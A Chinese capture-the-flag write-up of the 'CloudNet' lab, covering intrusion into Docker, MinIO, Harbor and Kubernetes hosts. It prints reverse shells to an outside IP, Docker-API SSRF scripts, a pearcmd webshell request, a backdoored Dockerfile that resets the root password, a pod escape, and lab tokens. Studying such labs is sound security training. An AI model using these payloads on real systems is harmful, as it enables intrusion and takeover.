---
title: 春秋云镜-CloudNet
author: fffffilm
blog_name: fffffilm's learning
blog_url: http://fffffilm.top/
source_url: http://fffffilm.top/2025/12/12/CloudNet
published_at: '2025-12-12'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- docker
- k8s
- minio
- habor
summary: enjoy learning
license: 版权归原作者所有
content_hash: sha256:076145c46ca7ddef2455c2cb4cf94523f758f8250eff2aa259bb08f62f867749
---

> **原文标题**：春秋云镜-CloudNet
> **作者 / 博客**：fffffilm（[fffffilm's learning](http://fffffilm.top/)）
> **原文链接**：<http://fffffilm.top/2025/12/12/CloudNet>
> **发布日期**：2025-12-12 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

云！吸溜吸溜😋

# CloudNet

本人对云方面的知识实在欠缺，这篇文章基本都是抄的大头师傅的思路，tql。

## flag1

fscan扫描

```cmd
fscan -h 39.98.125.32

   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.3
start infoscan
39.98.125.32:22 open
39.98.125.32:80 open
39.98.125.32:8080 open
[*] alive ports len is: 3
start vulscan
[*] WebTitle http://39.98.125.32       code:200 len:12592  title:广城市人民医院
[*] WebTitle http://39.98.125.32:8080  code:200 len:282    title:None
```

默认密码登录：xadmin/o2oa@2022

然后点击服务管理->代理配置，再添加这个

```java
var a = mainOutput();
function mainOutput() {
    var classLoader = Java.type("java.lang.ClassLoader");
    var systemClassLoader = classLoader.getSystemClassLoader();
    var runtimeMethod = systemClassLoader.loadClass("java.lang.Runtime");
    var getRuntime = runtimeMethod.getDeclaredMethod("getRuntime");
    var runtime = getRuntime.invoke(null);
    var exec = runtimeMethod.getDeclaredMethod("exec", Java.type("java.lang.String"));
    exec.invoke(runtime, "bash -c {echo,YmFzaCAtaSA+Ji9kZXYvdGNwLzE4NS4yNDQuMC4xMDgvMjMzMyAwPiYx}|{base64,-d}|{bash,-i}");
}
```

![image-20250606104851146](./images/01.webp)

弹到shell了。

![image-20250606104950655](./images/02.webp)

里面很多命令都没有，但是有wget，可以直接上线一下。但是也没有什么意义了，这是一个docker容器。

## flag2（172.22.18.23）

拿到minio的ak-sk

![image-20250606110434564](./images/03.webp)

这里面还有个网段，扫一下看看。

```bash
172.22.18.61:22 open
172.22.18.29:22 open
172.22.18.61:80 open
172.22.18.64:80 open
172.22.18.64:22 open
172.22.18.23:80 open
172.22.18.23:22 open
172.22.18.23:8080 open
172.22.18.29:9000 open
172.22.18.61:10250 open
[*] WebTitle: http://172.22.18.64       code:200 len:785    title:Harbor
[+] InfoScan:http://172.22.18.64       [Harbor]
[*] WebTitle: http://172.22.18.23:8080  code:200 len:282    title:None
[*] WebTitle: http://172.22.18.23       code:200 len:12592  title:广城市人民医院
[*] WebTitle: http://172.22.18.29:9000  code:307 len:43     title:None 跳转url: http://172.22.18.29:9000/minio/
[*] WebTitle: https://172.22.18.61:10250 code:404 len:19     title:None
[*] WebTitle: http://172.22.18.61       code:200 len:8710   title:医院内部平台
[*] WebTitle: http://172.22.18.29:9000/minio/ code:200 len:2281   title:MinIO Browser
[+] http://172.22.18.64/swagger.json poc-yaml-swagger-ui-unauth [{path swagger.json}]
```

把代理做了，minio同步配置

> nohup ./agent_linux_x64 -rhost 185.244.0.108 -rport 9999 > agent.log 2>&1 &
>
> ./admin_linux_x64 -lport 9999

```json
"store": {
        "minio": {
            "protocol": "min",
            "username": "bxBZOXDlizzuujdR",
            "password": "TGdtqwJbBrEMhCCMDVtlHKU=",
            "host": "172.22.18.29",
            "port": 9000,
            "name": "o2oa"
        }
    },
```

登录之后上传一个木马

![image-20250606111642167](./images/04.webp)

会同步到入口的80站上面去，等待同步之后连接即可。

![image-20250606115147079](./images/05.webp)

## flag3（172.22.18.64）

再看到我们的入口的docker容器的扫描结果

> 172.22.18.61 极致CMS
> 172.22.18.29 minio
> 172.22.18.64 Harbor
> 172.22.18.23 外网（已拿下）

有个Harbor未授权，泄露了public/mysql:5.6镜像

![image-20250606114435623](./images/06.webp)

先配一个docker的设置，这里我给虚拟机配了全局代理，所以只要加一下insecure-registries就行。

```bash
vim /etc/docker/daemon.json
{
  "insecure-registries": ["172.22.18.64"]
}

sudo systemctl daemon-reload && sudo systemctl restart docker
```

现在就拉下来了

![image-20250606115819835](./images/07.webp)

```bash
docker pull 172.22.18.64/public/mysql:5.6

docker run -itd 172.22.18.64/public/mysql:5.6

docker exec -it 255028d95013 /bin/bash
```

测试发现没有wget和curl，大头师傅用exec来解决这个问题

![image-20250606120105037](./images/08.webp)

1. 创建一个172.22.18.64/public/mysql:5.6镜像的容器，Privileged为true，挂载宿主机的/到容器内的/mnt目录，将响应包中的id保存到/tmp/id（此id为容器id，所以截取一部分即可），此时容器为Create状态
2. 将容器启动，启动容器需要容器id，从/tmp/id中读取即可，此时容器为Running状态
3. 为容器创建一条命令，命令的具体内容为反弹shell到外网入口机的19999端口，将响应包中的id保存到/tmp/id（此id为命令id，必须要截取完整，通过cut命令进行截取），此时命令还未被执行
4. 根据前面截取的命令id执行命令，tty为false表示不交互

```bash
#!/usr/bin/env bash

# 1
exec 3<>/dev/tcp/172.17.0.1/2375
lines=(
    'POST /containers/create HTTP/1.1'
    'Host: 172.17.0.1:2375'
    'Connection: close'
    'Content-Type: application/json'
    'Content-Length: 133'
    ''
    '{"HostName":"remoteCreate","User":"root","Image":"172.22.18.64/public/mysql:5.6","HostConfig":{"Binds":["/:/mnt"],"Privileged":true}}'
)
printf '%s\r\n' "${lines[@]}" >&3
while read -r data <&3; do
    echo $data
    if [[ $data == '{"Id":"'* ]]; then
        echo $data | cut -c 8-12 > /tmp/id
    fi
done
exec 3>&-

# 2
exec 3<>/dev/tcp/172.17.0.1/2375
lines=(
    "POST /containers/`cat /tmp/id`/start HTTP/1.1"
    'Host: 172.17.0.1:2375'
    'Connection: close'
    'Content-Type: application/x-www-form-urlencoded'
    'Content-Length: 0'
    ''
)
printf '%s\r\n' "${lines[@]}" >&3
while read -r data <&3; do
    echo $data
done
exec 3>&-

# 3
exec 3<>/dev/tcp/172.17.0.1/2375
lines=(
    "POST /containers/`cat /tmp/id`/exec HTTP/1.1"
    'Host: 172.17.0.1:2375'
    'Connection: close'
    'Content-Type: application/json'
    'Content-Length: 75'
    ''
    '{"Cmd": ["/bin/bash", "-c", "bash -i >& /dev/tcp/172.22.18.23/19999 0>&1"]}'
)
printf '%s\r\n' "${lines[@]}" >&3
while read -r data <&3; do
    echo $data
    if [[ $data == '{"Id":"'* ]]; then
        echo $data | cut -c 8-71 > /tmp/id
    fi
done
exec 3>&-

# 4
exec 3<>/dev/tcp/172.17.0.1/2375
lines=(
    "POST /exec/`cat /tmp/id`/start HTTP/1.1"
    'Host: 172.17.0.1:2375'
    'Connection: close'
    'Content-Type: application/json'
    'Content-Length: 27'
    ''
    '{"Detach":true,"Tty":false}'
)
printf '%s\r\n' "${lines[@]}" >&3
while read -r data <&3; do
    echo $data
done
exec 3>&-
```

写入到23的/var/www/html目录的Dockerfile里面

```dockerfile
FROM 172.22.18.64/public/mysql:5.6

RUN echo IyEvdXNyL2Jpbi9lbnYgYmFzaAoKIyAxCmV4ZWMgMzw+L2Rldi90Y3AvMTcyLjE3LjAuMS8yMzc1CmxpbmVzPSgKICAgICdQT1NUIC9jb250YWluZXJzL2NyZWF0ZSBIVFRQLzEuMScKICAgICdIb3N0OiAxNzIuMTcuMC4xOjIzNzUnCiAgICAnQ29ubmVjdGlvbjogY2xvc2UnCiAgICAnQ29udGVudC1UeXBlOiBhcHBsaWNhdGlvbi9qc29uJwogICAgJ0NvbnRlbnQtTGVuZ3RoOiAxMzMnCiAgICAnJwogICAgJ3siSG9zdE5hbWUiOiJyZW1vdGVDcmVhdGUiLCJVc2VyIjoicm9vdCIsIkltYWdlIjoiMTcyLjIyLjE4LjY0L3B1YmxpYy9teXNxbDo1LjYiLCJIb3N0Q29uZmlnIjp7IkJpbmRzIjpbIi86L21udCJdLCJQcml2aWxlZ2VkIjp0cnVlfX0nCikKcHJpbnRmICclc1xyXG4nICIke2xpbmVzW0BdfSIgPiYzCndoaWxlIHJlYWQgLXIgZGF0YSA8JjM7IGRvCiAgICBlY2hvICRkYXRhCiAgICBpZiBbWyAkZGF0YSA9PSAneyJJZCI6IicqIF1dOyB0aGVuCiAgICAgICAgZWNobyAkZGF0YSB8IGN1dCAtYyA4LTEyID4gL3RtcC9pZAogICAgZmkKZG9uZQpleGVjIDM+Ji0KCiMgMgpleGVjIDM8Pi9kZXYvdGNwLzE3Mi4xNy4wLjEvMjM3NQpsaW5lcz0oCiAgICAiUE9TVCAvY29udGFpbmVycy9gY2F0IC90bXAvaWRgL3N0YXJ0IEhUVFAvMS4xIgogICAgJ0hvc3Q6IDE3Mi4xNy4wLjE6MjM3NScKICAgICdDb25uZWN0aW9uOiBjbG9zZScKICAgICdDb250ZW50LVR5cGU6IGFwcGxpY2F0aW9uL3gtd3d3LWZvcm0tdXJsZW5jb2RlZCcKICAgICdDb250ZW50LUxlbmd0aDogMCcKICAgICcnCikKcHJpbnRmICclc1xyXG4nICIke2xpbmVzW0BdfSIgPiYzCndoaWxlIHJlYWQgLXIgZGF0YSA8JjM7IGRvCiAgICBlY2hvICRkYXRhCmRvbmUKZXhlYyAzPiYtCgojIDMKZXhlYyAzPD4vZGV2L3RjcC8xNzIuMTcuMC4xLzIzNzUKbGluZXM9KAogICAgIlBPU1QgL2NvbnRhaW5lcnMvYGNhdCAvdG1wL2lkYC9leGVjIEhUVFAvMS4xIgogICAgJ0hvc3Q6IDE3Mi4xNy4wLjE6MjM3NScKICAgICdDb25uZWN0aW9uOiBjbG9zZScKICAgICdDb250ZW50LVR5cGU6IGFwcGxpY2F0aW9uL2pzb24nCiAgICAnQ29udGVudC1MZW5ndGg6IDc1JwogICAgJycKICAgICd7IkNtZCI6IFsiL2Jpbi9iYXNoIiwgIi1jIiwgImJhc2ggLWkgPiYgL2Rldi90Y3AvMTcyLjIyLjE4LjIzLzE5OTk5IDA+JjEiXX0nCikKcHJpbnRmICclc1xyXG4nICIke2xpbmVzW0BdfSIgPiYzCndoaWxlIHJlYWQgLXIgZGF0YSA8JjM7IGRvCiAgICBlY2hvICRkYXRhCiAgICBpZiBbWyAkZGF0YSA9PSAneyJJZCI6IicqIF1dOyB0aGVuCiAgICAgICAgZWNobyAkZGF0YSB8IGN1dCAtYyA4LTcxID4gL3RtcC9pZAogICAgZmkKZG9uZQpleGVjIDM+Ji0KCiMgNApleGVjIDM8Pi9kZXYvdGNwLzE3Mi4xNy4wLjEvMjM3NQpsaW5lcz0oCiAgICAiUE9TVCAvZXhlYy9gY2F0IC90bXAvaWRgL3N0YXJ0IEhUVFAvMS4xIgogICAgJ0hvc3Q6IDE3Mi4xNy4wLjE6MjM3NScKICAgICdDb25uZWN0aW9uOiBjbG9zZScKICAgICdDb250ZW50LVR5cGU6IGFwcGxpY2F0aW9uL2pzb24nCiAgICAnQ29udGVudC1MZW5ndGg6IDI3JwogICAgJycKICAgICd7IkRldGFjaCI6dHJ1ZSwiVHR5IjpmYWxzZX0nCikKcHJpbnRmICclc1xyXG4nICIke2xpbmVzW0BdfSIgPiYzCndoaWxlIHJlYWQgLXIgZGF0YSA8JjM7IGRvCiAgICBlY2hvICRkYXRhCmRvbmUKZXhlYyAzPiYtCgoK | base64 -d > /tmp/1.sh
RUN chmod +x /tmp/1.sh && /tmp/1.sh
```

然后到tmp目录写一个重定向的php文件，这里是因为有时候靶机会同步文件，导致index.html又恢复了。而有index.html这个sstf会优先请求index.html所以打不成功。

```bash
cd /tmp
vim index.php
```

内容如下

```php
<?php
header('Location: http://127.0.0.1:2375/build?remote=http://172.22.18.23/Dockerfile&nocache=true&t=evil:1', false, 307);
```

再`php -S 0.0.0.0:8081`.

```http
POST /minio/webrpc HTTP/1.1
Host: 172.22.18.23:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/87.0.4280.141 Safari/537.36
Content-Type: application/json
Content-Length: 76

{"id":1,"jsonrpc":"2.0","params":{"token":"Test"},"method":"web.LoginSTS"}
```

这里如果用yakit需要设置真实IP

![image-20250606122430961](./images/09.webp)

这样就是正确的了。

![image-20250606122526113](./images/10.webp)

然后cd到挂载的目录读flag。

![image-20250606122634119](./images/11.webp)

再写个公钥，这里的公钥其实是写在172.22.18.29这个机器上的。

![image-20250606123201234](./images/12.webp)

## flag4（172.22.18.61）

直接打这个极致CMS

```http
GET /index.php?+config-create+/&l=../../../../../../../../../../../usr/local/lib/php/pearcmd&/<?=eval($_POST[1]);?>+/var/www/html/shell.php HTTP/1.1
Host: 172.22.18.61
Pragma: no-cache
Cache-Control: no-cache
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Cookie: PHPSESSID=4c0847ef686e7c800b472dd0972896eb
Connection: close
```

里面没有flag，找到数据库的配置文件

![image-20250606113131282](./images/13.webp)

```php
<?php return array (
  'db' =>
  array (
    'host' => 'mysql',
    'dbname' => 'jizhicms',
    'username' => 'root',
    'password' => 'Mysqlroot@!123',
    'prefix' => 'jz_',
    'port' => '3306',
  ),
  'redis' =>
  array (
    'SAVE_HANDLE' => 'Redis',
    'HOST' => '127.0.0.1',
    'PORT' => 6379,
    'AUTH' => NULL,
    'TIMEOUT' => 0,
    'RESERVED' => NULL,
    'RETRY_INTERVAL' => 100,
    'RECONNECT' => false,
    'EXPIRE' => 1800,
  ),
  'APP_DEBUG' => true,
); ?>
```

![image-20250606113929980](./images/14.webp)

mysql里面读到的k8s的token权限比web权限更高

![image-20250606123459028](./images/15.webp)

拿到token

```
eyJhbGciOiJSUzI1NiIsImtpZCI6IlRSaDd3eFBhYXFNTkg5OUh0TnNwcW00c0Zpand4LUliXzNHRU1raXFjTzQifQ.eyJhdWQiOlsiYXBpIiwiaXN0aW8tY2EiXSwiZXhwIjoxNzk2OTcxNjA2LCJpYXQiOjE3NjU0MzU2MDYsImlzcyI6Imh0dHBzOi8va3ViZXJuZXRlcy5kZWZhdWx0LnN2YyIsImp0aSI6IjlhNDBmZDBkLTM2NWItNDZjYi05MDkwLTRhNjM5NDczMmQ0MSIsImt1YmVybmV0ZXMuaW8iOnsibmFtZXNwYWNlIjoiZGVmYXVsdCIsIm5vZGUiOnsibmFtZSI6Im5vZGUyIiwidWlkIjoiYjAzYjUwZTgtOTBkOS00YjdkLWFmM2EtMGZiMjY3MWUyNjFmIn0sInBvZCI6eyJuYW1lIjoibXlzcWwtNmRmODc2ZDZkYy1mNnFmZyIsInVpZCI6ImNmMzMyYjUxLWM2NDYtNDExNi04ZGRhLTFmMDJiZTAyM2FmZSJ9LCJzZXJ2aWNlYWNjb3VudCI6eyJuYW1lIjoibXlzcWwiLCJ1aWQiOiJhNTMyNDZlNy0yZDFkLTQxMzMtOGM4OS05ZGNhMWI5YmIxNGYifSwid2FybmFmdGVyIjoxNzY1NDM5MjEzfSwibmJmIjoxNzY1NDM1NjA2LCJzdWIiOiJzeXN0ZW06c2VydmljZWFjY291bnQ6ZGVmYXVsdDpteXNxbCJ9.JPUN8F2m6PWg81-bORgzW4WfQrYL-yLeOBA-0GvTSesP29KbWQ3BGOTTbNdPJLGnixfbjUh_TPArAyyPHG0iELRQvF6w8HXxiwiPOL8sXifq7YFV6qd-Ni96W-2lTo8hGLwZL3AeFs4_S11IJd06uGxavQIih3qho8FFbRsmiSUSPW9G55G4uAJIWI6ZwNFw_Wmsa6bjCR3MJMkWyX_-QJi0qsRih1CfieHLFBr-3kYgTWhvf3aGBL1sET43FDmKw7oLUXaXN_JAPtSCLCxzDMZfM6lyx0puhRUmdomgESxdGMIaoFWkxrI-DSNpiuppJWDiENFeMBIohNG51NyPVQ
```

现在要搭二层代理，

然后这个极致cms是一个k8s的容器,然后还不出网。所以我们直接做http代理。这个web服务是映射了一个端口在172.22.18.61这个主机这里。所以我们拿的shell其实不是172.22.18.61的，而是这个k8s容器的，然后我们必须要通过这个k8s容器来打k8s。

在kali攻击机运行（我直接代理了整个虚拟机流量，请自行调整）

```bash
python neoreg.py -k 12345678 -u http://172.22.18.61/tunnel.php -l 0.0.0.0 -p 9997
```

这一步之后在kali开放9997端口作为socks代理，配置实现如下

![image-20251211151919054](./images/16.webp)

编写YAML启动容器进行逃逸，注意需要容忍node.kubernetes.io/unschedulable:NoSchedule污点：

```yaml
apiVersion: v1
kind: Config
clusters:
  - name: my-cluster
    cluster:
      server: https://10.68.0.1/
      # certificate-authority: /path/to/ca.crt  # 替换为你的 CA 证书路径。如果无需 CA 验证，可删除此行
      insecure-skip-tls-verify: true  # 如果你想跳过证书验证，请取消此行注释（已修正缩进和空格）
users:
  - name: my-user
    user:
      token: eyJhbGciOiJSUzI1NiIsImtpZCI6IlRSaDd3eFBhYXFNTkg5OUh0TnNwcW00c0Zpand4LUliXzNHRU1raXFjTzQifQ.eyJhdWQiOlsiYXBpIiwiaXN0aW8tY2EiXSwiZXhwIjoxNzk2OTcxNjA2LCJpYXQiOjE3NjU0MzU2MDYsImlzcyI6Imh0dHBzOi8va3ViZXJuZXRlcy5kZWZhdWx0LnN2YyIsImp0aSI6IjlhNDBmZDBkLTM2NWItNDZjYi05MDkwLTRhNjM5NDczMmQ0MSIsImt1YmVybmV0ZXMuaW8iOnsibmFtZXNwYWNlIjoiZGVmYXVsdCIsIm5vZGUiOnsibmFtZSI6Im5vZGUyIiwidWlkIjoiYjAzYjUwZTgtOTBkOS00YjdkLWFmM2EtMGZiMjY3MWUyNjFmIn0sInBvZCI6eyJuYW1lIjoibXlzcWwtNmRmODc2ZDZkYy1mNnFmZyIsInVpZCI6ImNmMzMyYjUxLWM2NDYtNDExNi04ZGRhLTFmMDJiZTAyM2FmZSJ9LCJzZXJ2aWNlYWNjb3VudCI6eyJuYW1lIjoibXlzcWwiLCJ1aWQiOiJhNTMyNDZlNy0yZDFkLTQxMzMtOGM4OS05ZGNhMWI5YmIxNGYifSwid2FybmFmdGVyIjoxNzY1NDM5MjEzfSwibmJmIjoxNzY1NDM1NjA2LCJzdWIiOiJzeXN0ZW06c2VydmljZWFjY291bnQ6ZGVmYXVsdDpteXNxbCJ9.JPUN8F2m6PWg81-bORgzW4WfQrYL-yLeOBA-0GvTSesP29KbWQ3BGOTTbNdPJLGnixfbjUh_TPArAyyPHG0iELRQvF6w8HXxiwiPOL8sXifq7YFV6qd-Ni96W-2lTo8hGLwZL3AeFs4_S11IJd06uGxavQIih3qho8FFbRsmiSUSPW9G55G4uAJIWI6ZwNFw_Wmsa6bjCR3MJMkWyX_-QJi0qsRih1CfieHLFBr-3kYgTWhvf3aGBL1sET43FDmKw7oLUXaXN_JAPtSCLCxzDMZfM6lyx0puhRUmdomgESxdGMIaoFWkxrI-DSNpiuppJWDiENFeMBIohNG51NyPVQ
contexts:
  - name: my-context
    context:
      cluster: my-cluster
      user: my-user
current-context: my-context
```

利用kubectl连接查看node，需要注意这里靶机将master节点被标记为SchedulingDisabled（不可调度）

```bash
kubectl --kubeconfig k8s.yaml get nodes
```

![image-20251211152318597](./images/17.webp)

并且还存在node.kubernetes.io/unschedulable:NoSchedule污点

```bash
kubectl --kubeconfig k8s.yaml describe node master
```

![image-20251211152128429](./images/18.webp)

我们用uncordon将master节点标记为可调度状态

```bash
kubectl --kubeconfig k8s.yaml uncordon master
```

![image-20251211152352517](./images/19.webp)

编写YAML启动容器进行逃逸，注意需要容忍node.kubernetes.io/unschedulable:NoSchedule污点：

```yml
apiVersion: v1
kind: Pod
metadata:
  name: evilpod1
spec:
  nodeName: node1   # 如果要调度到 node2 或 master，修改这里即可
  tolerations:
    - key: "node.kubernetes.io/unschedulable"
      operator: "Exists"
      effect: "NoSchedule"
  containers:
    - name: mycontainer
      image: 172.22.18.64/public/mysql:5.6
      command: ["/bin/sleep", "3650d"]
      volumeMounts:
        - name: aaa
          mountPath: /aaa
  volumes:
    - name: aaa
      hostPath:
        path: /
        type: Directory
```

```bash
kubectl --kubeconfig k8s.yaml apply -f mysql.yaml
kubectl --kubeconfig k8s.yaml exec -it evilpod1 -- /bin/sh
```

![image-20251211152829326](./images/20.webp)

flag{844a1079-9acf-49f0-87c2-0e6b99a92202}

## flag5(node2)

同理改一下name和nodename即可

![image-20251211153053188](./images/21.webp)

## flag6(master)

同理

![image-20251211153201718](./images/22.webp)

## flag7(hospital/flag)

继续在master节点进行操作，拿一下三个节点的ip

![image-20251211153337001](./images/23.webp)

再写一个公钥进去

```bash
echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQC8ip+V2lsXqRwQR4yuF3ru0LzSjf69MrgLzHpoTm1aXk8Z17/Yp9iPGS3M8IVSlUgto7TRD3JcWDB4QJARyn5cnG8vw5k5mty/qHLfNPDtrRrPEKBOqt+NtJbQugqo4p4YCxPrnAh+XPlbW6pixI9TpuHaXW7U3mAWhHssKZUS0a6+atiRuzNCCUpjRQvE4KCtzpxsImIwrwpxxn5zPYtpYcZhOKkZqzWyaifpnmyW9BhXwDi6CsMjZF4bPsE9TVuYAZKIp1JKpY0ve914GuEcqh7oY3iA1dydIJ4CA6h7oMG0QgHyJmKICVKod8YXAH3wKmolmNmX38FnWHpJBdDE9C9DykoEyRsvptyJOhDhayw4uYBSSWKnbjMSszOEP45mQ8nsQ6Qu7h2olkUix2xL92GwxZuNnFzACuXTsMdDDh16W3CQdcargLiEGrPVQ98yB0IMJjbltnH98S/SkfVYpE+SMYLxXktfnY0jkT/taZH07IYFI80YgK6hUvVC6Ns= [email protected]" >> /aaa/root/.ssh/authorized_keys
```

然后就可以ssh进去了，可用发现一个新的网段172.22.50.75，但是好像没什么用

![image-20251211154749683](./images/24.webp)

继续看k8s，发现了harbor的账号密码：admin/password@nk9DLwqce

```bash
kubectl --kubeconfig k8s.yaml get secrets
kubectl --kubeconfig k8s.yaml get secrets harbor-registry-secret -o jsonpath='{.data}'
```

![image-20251211154407538](./images/25.webp)

![image-20251211154310610](./images/26.webp)

登录进去之后发现还有一个私有镜像

![image-20251211154947465](./images/27.webp)

里面有一个flag，我们先docker login一下，然后把docker 镜像拉下来

![image-20251211160147835](./images/28.webp)

进去镜像读取flag。

![image-20251211160847472](./images/29.webp)

## flag8(hospital/system)

发现habor会定时拉取hospital/system镜像

![image-20251211160434175](./images/30.webp)

把system镜像拉取下来进去看一下，发现web目录有一个p.php

并且前面发现有个172.22.50.45网段，扫一下发现存了一个web服务。curl一下172.22.50.45发现也存在，所以可以猜测这个80端口是hospital/system镜像映射出来的

![image-20251211164110982](./images/31.webp)

![image-20251211163641611](./images/32.webp)

写一个dockerfile，写入了一句话木马，并且把root用户密码改成password（方便www-data提权至root）

```dockerfile
FROM 172.22.18.64/hospital/system

RUN echo ZWNobyAnPD9waHAgZXZhbCgkX1BPU1RbMV0pOz8+JyA+IC92YXIvd3d3L2h0bWwvc2hlbGwucGhwICYmIGNobW9kIHUrcyAvdXNyL2Jpbi9maW5k | base64 -d | bash && echo password | echo ZWNobyAicm9vdDpwYXNzd29yZCIgfCBjaHBhc3N3ZA== | base64 -d | bash

ENTRYPOINT ["/usr/sbin/apache2ctl", "-D", "FOREGROUND"]
```

建一个docker镜像，再push上去

```bash
docker pull 172.22.18.64/hospital/system
docker build -t 172.22.18.64/hospital/system .
docker push 172.22.18.64/hospital/system
```

![image-20251211161540371](./images/33.webp)

然后等待habor自动拉取我们的镜像

![image-20251211162325679](./images/34.webp)

现在就有一个shell了，用ssh做一层代理

```cmd
ssh -L 9999:172.22.50.45:80 root@172.22.15.75
```

现在就可以连接webshell了。

![image-20251211163145135](./images/35.webp)

在marster节点上传一个busybox

```
scp busybox-i686 [email protected]:/root/
```

![image-20251211164435630](./images/36.webp)

```bash
./busybox-i686 nc -lvp 2333
script /dev/null
su
```

![image-20251211164602535](./images/37.webp)

发现这个docker是特权模式启动的，那直接挂载一个宿主机的目录就可以提权了。

mkdir /film && mount /dev/vda3 /film

![image-20251211164850469](./images/38.webp)

## 参考文章

> [靶场复现计划 春秋云境 CloudNet](https://mp.weixin.qq.com/s?__biz=MzkxOTYwMDI2OA==&mid=2247484301&idx=1&sn=cc09d0ed73141c9df1190979180a4bb6&chksm=c0ae5dcfa0d7887a98bb6a0cdaf1e8073a303810c3e3f3b108a414c0e9838315c9b632a0bcc9&mpshare=1&scene=23&srcid=1221aC8LPQgp2Me6UOzCbFUL&sharer_shareinfo=cc8e1001cfbaa9adac5db369d596f7ff&sharer_shareinfo_first=9937757a34d1c34793d7d40dc9fa2b7b#rd)
